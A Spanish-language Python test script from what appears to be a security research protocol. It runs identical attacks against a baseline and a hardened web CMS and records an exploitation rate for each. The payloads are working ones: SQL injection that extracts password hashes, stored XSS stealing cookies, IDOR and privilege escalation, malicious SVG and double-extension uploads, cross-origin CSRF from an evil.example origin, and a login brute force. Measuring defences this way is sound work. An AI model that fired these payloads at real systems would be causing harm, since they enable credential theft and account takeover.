"""Pruebas manuales automatizadas (fase 4 del protocolo, apartado 4.3.1).

Ejecuta los mismos ataques contra la línea base y la versión segura y guarda
las peticiones, las respuestas resumidas y el veredicto de cada intento.
Uso: python abuse_tests.py <nombre> <url_base> <salida.json>
"""
import io
import json
import os
import re
import sys
import time

import requests
import urllib3

urllib3.disable_warnings()
PASSWORD = os.environ["DEMO_PASSWORD"]
NAME, BASE, OUT = sys.argv[1], sys.argv[2].rstrip("/"), sys.argv[3]
results = []


def record(vector, abuse, attempt, exploited, evidence):
    results.append({"vector": vector, "abuso": abuse, "intento": attempt,
                    "explotado": bool(exploited), "evidencia": evidence[:400]})
    print(f"[{NAME}] {vector:<18} {'EXPLOTADO' if exploited else 'bloqueado':<10} {attempt}")


def session_for(username, password=PASSWORD):
    s = requests.Session()
    s.verify = False
    r = s.get(f"{BASE}/cuenta/entrar/")
    token = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text).group(1)
    r = s.post(f"{BASE}/cuenta/entrar/", data={"username": username, "password": password,
               "csrfmiddlewaretoken": token}, headers={"Referer": f"{BASE}/cuenta/entrar/"}, allow_redirects=False)
    return s, r


def csrf_from(s, path):
    r = s.get(f"{BASE}{path}")
    m = re.search(r'name="csrfmiddlewaretoken" value="([^"]+)"', r.text)
    return m.group(1) if m else ""


def post_form(s, path, data, files=None, token_page=None):
    token = csrf_from(s, token_page or path)
    data = dict(data, csrfmiddlewaretoken=token)
    return s.post(f"{BASE}{path}", data=data, files=files, headers={"Referer": f"{BASE}{token_page or path}"},
                  allow_redirects=False)


def find_article_id(s, title):
    r = s.get(f"{BASE}/panel/")
    m = re.search(r'href="/articulos/(\d+)/">' + re.escape(title), r.text)
    return int(m.group(1)) if m else None


def category_id(s):
    r = s.get(f"{BASE}/articulos/nuevo/")
    return re.search(r'<option value="(\d+)"', r.text).group(1)


autor1, _ = session_for("autor1")
autor2, _ = session_for("autor2")
editor1, _ = session_for("editor1")
cat = category_id(autor1)
draft_id = find_article_id(autor1, "Borrador privado de autor1")

# ---------------- 1. Inyección SQL --------------------------------------
payload = "zzz' UNION SELECT id, username || ':' || password, 'x' FROM auth_user --"
r = requests.get(f"{BASE}/", params={"q": payload}, verify=False)
leak = re.findall(r"(autor1|editor1|admin1):((?:pbkdf2_sha256|argon2)[^<]{0,30})", r.text)
record("Inyección", "-", "UNION en la búsqueda para extraer hashes de auth_user", leak,
       f"HTTP {r.status_code}; hashes filtrados: {len(leak)} {leak[:1]}")
r = requests.get(f"{BASE}/", params={"q": "' OR 1=1 --"}, verify=False)
exposed = "Borrador privado de autor1" in r.text
record("Inyección", "-", "' OR 1=1 -- para listar borradores", exposed, f"HTTP {r.status_code}; borrador visible: {exposed}")

# ---------------- 2. XSS almacenado (Abuso 1) ---------------------------
xss = '<p>Nota</p><script>alert(document.cookie)</script><img src=x onerror=alert(1)>'
post_form(autor1, "/articulos/nuevo/", {"title": "Artículo XSS", "category": cat, "body": xss})
xss_id = find_article_id(autor1, "Artículo XSS")
r = editor1.get(f"{BASE}/articulos/{xss_id}/")
live = "<script>alert(document.cookie)</script>" in r.text or "onerror=alert(1)" in r.text
record("XSS", "Abuso 1", "Script en el cuerpo de un borrador, visto por el editor", live,
       f"HTTP {r.status_code}; script presente sin escapar: {live}")

# ---------------- 3. Control de acceso (Abuso 2 y escalada) -------------
r = autor2.get(f"{BASE}/articulos/{draft_id}/")
leak = "Contenido confidencial" in r.text
record("Control de acceso", "Abuso 2", "autor2 lee el borrador de autor1 por su identificador", leak, f"HTTP {r.status_code}")
r = post_form(autor2, f"/articulos/{draft_id}/editar/",
              {"title": "Modificado por autor2", "category": cat, "body": "<p>x</p>"}, token_page="/articulos/nuevo/")
changed = find_article_id(autor1, "Modificado por autor2") is not None
record("Control de acceso", "Abuso 2", "autor2 modifica el borrador de autor1 (IDOR)", changed, f"HTTP {r.status_code}")
r = post_form(autor1, f"/articulos/{xss_id}/publicar/", {}, token_page="/articulos/nuevo/")
pub = "Artículo XSS" in requests.get(f"{BASE}/", verify=False).text
record("Control de acceso", "-", "autor1 (sin permiso) publica su artículo", pub, f"HTTP {r.status_code}")
uid = 1  # autor1 es el primer usuario creado en ambas versiones
had = 'href="/categorias/"' in autor1.get(f"{BASE}/panel/").text
r = post_form(autor1, f"/usuarios/{uid}/rol/", {"role": "Administrador", "password": PASSWORD},
              token_page="/articulos/nuevo/")
now = 'href="/categorias/"' in autor1.get(f"{BASE}/panel/").text
record("Control de acceso", "-", "autor1 se asigna el rol de administrador (escalada)", now and not had,
       f"HTTP {r.status_code}; acceso a gestión de categorías antes={had} después={now}")

# ---------------- 4. Subida de archivos (Abuso 3) -----------------------
target = find_article_id(autor1, "Artículo XSS") or find_article_id(autor1, "Modificado por autor2") or draft_id
cases = [
    ("imagen.jpg.html", b"<html><body><script>alert(document.domain)</script></body></html>", "image/jpeg",
     "Doble extensión .jpg.html con MIME falsificado"),
    ("logo.svg", b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>', "image/svg+xml",
     "SVG con script incrustado"),
]
for fname, content, mime, label in cases:
    r = post_form(autor1, f"/articulos/{target}/imagen/", {}, files={"image": (fname, io.BytesIO(content), mime)},
                  token_page=f"/articulos/{target}/editar/")
    page = autor1.get(f"{BASE}/articulos/{target}/").text
    m = re.search(r'href="(/media/[^"]*' + re.escape(fname.split(".")[0]) + r'[^"]*)"', page)
    exploited, ev = False, f"subida HTTP {r.status_code}"
    if m:
        served = requests.get(BASE + m.group(1), verify=False)
        ctype = served.headers.get("Content-Type", "")
        exploited = "<script>" in served.text and ("html" in ctype or "svg" in ctype)
        ev += f"; servido en {m.group(1)} como {ctype}"
    record("Subida de archivos", "Abuso 3", label, exploited, ev)

# ---------------- 5. CSRF (Abuso 5) -------------------------------------
post_form(autor1, "/articulos/nuevo/", {"title": "Objetivo CSRF", "category": cat, "body": "<p>x</p>"})
csrf_id = find_article_id(autor1, "Objetivo CSRF")
evil = {"Origin": "https://evil.example", "Referer": "https://evil.example/trampa.html"}
r = editor1.post(f"{BASE}/articulos/{csrf_id}/publicar/", headers=evil, allow_redirects=False)
pub = "Objetivo CSRF" in requests.get(f"{BASE}/", verify=False).text
record("CSRF", "Abuso 5", "POST desde otro origen sin token para publicar", pub, f"HTTP {r.status_code}")
r = editor1.get(f"{BASE}/articulos/{csrf_id}/publicar/", headers={"Referer": "https://evil.example/trampa.html",
                "Sec-Fetch-Site": "cross-site", "Sec-Fetch-Mode": "navigate"}, allow_redirects=False)
pub = "Objetivo CSRF" in requests.get(f"{BASE}/", verify=False).text
record("CSRF", "Abuso 5", "Navegación GET desde otro origen a la URL de publicar", pub, f"HTTP {r.status_code}")
r = editor1.get(f"{BASE}/articulos/{csrf_id}/borrar/", headers={"Referer": "https://evil.example/"}, allow_redirects=False)
gone = find_article_id(autor1, "Objetivo CSRF") is None
record("CSRF", "Abuso 5", "Navegación GET desde otro origen a la URL de borrar", gone, f"HTTP {r.status_code}")

# ---------------- 6. Autenticación (Abuso 4) ----------------------------
s = None
for i in range(20):
    s, r = session_for("autor2", "clave-incorrecta-%d" % i)
s, r = session_for("autor2", PASSWORD)
ok = r.status_code == 302 and "/cuenta/entrar" not in r.headers.get("Location", "")
record("Autenticación", "Abuso 4", "20 contraseñas erróneas y después la correcta", ok,
       f"último HTTP {r.status_code} -> {r.headers.get('Location', '')}")

# ---------------- Comprobaciones complementarias ------------------------
_, r = session_for("editor1")
cookie = r.headers.get("Set-Cookie", "")
checks = {
    "cookie_httponly": "HttpOnly" in cookie, "cookie_secure": "Secure" in cookie,
    "cookie_samesite_strict": "SameSite=Strict" in cookie,
}
pre = requests.Session(); pre.verify = False
pre.get(f"{BASE}/cuenta/entrar/")
before = pre.cookies.get("sessionid")
h = requests.get(f"{BASE}/", verify=False).headers
checks.update({
    "hsts": "Strict-Transport-Security" in h, "csp": "Content-Security-Policy" in h,
    "nosniff": h.get("X-Content-Type-Options") == "nosniff", "x_frame_options": h.get("X-Frame-Options"),
})
r404 = requests.get(f"{BASE}/no-existe/", verify=False)
checks["debug_info_leak"] = "URLconf" in r404.text or "Traceback" in r404.text
checks["server_header"] = h.get("Server", "")

vectors = sorted({x["vector"] for x in results})
summary = {v: {"intentos": sum(1 for x in results if x["vector"] == v),
               "explotados": sum(1 for x in results if x["vector"] == v and x["explotado"])} for v in vectors}
total = sum(v["intentos"] for v in summary.values())
expl = sum(v["explotados"] for v in summary.values())
out = {"version": NAME, "base": BASE, "fecha": time.strftime("%Y-%m-%d %H:%M"), "resultados": results,
       "resumen": summary, "intentos": total, "explotados": expl,
       "tasa_explotacion": round(100 * expl / total, 1), "comprobaciones": checks}
json.dump(out, open(OUT, "w"), ensure_ascii=False, indent=2)
print(f"[{NAME}] tasa de explotación: {expl}/{total} = {out['tasa_explotacion']} %")
print(json.dumps(checks, ensure_ascii=False))
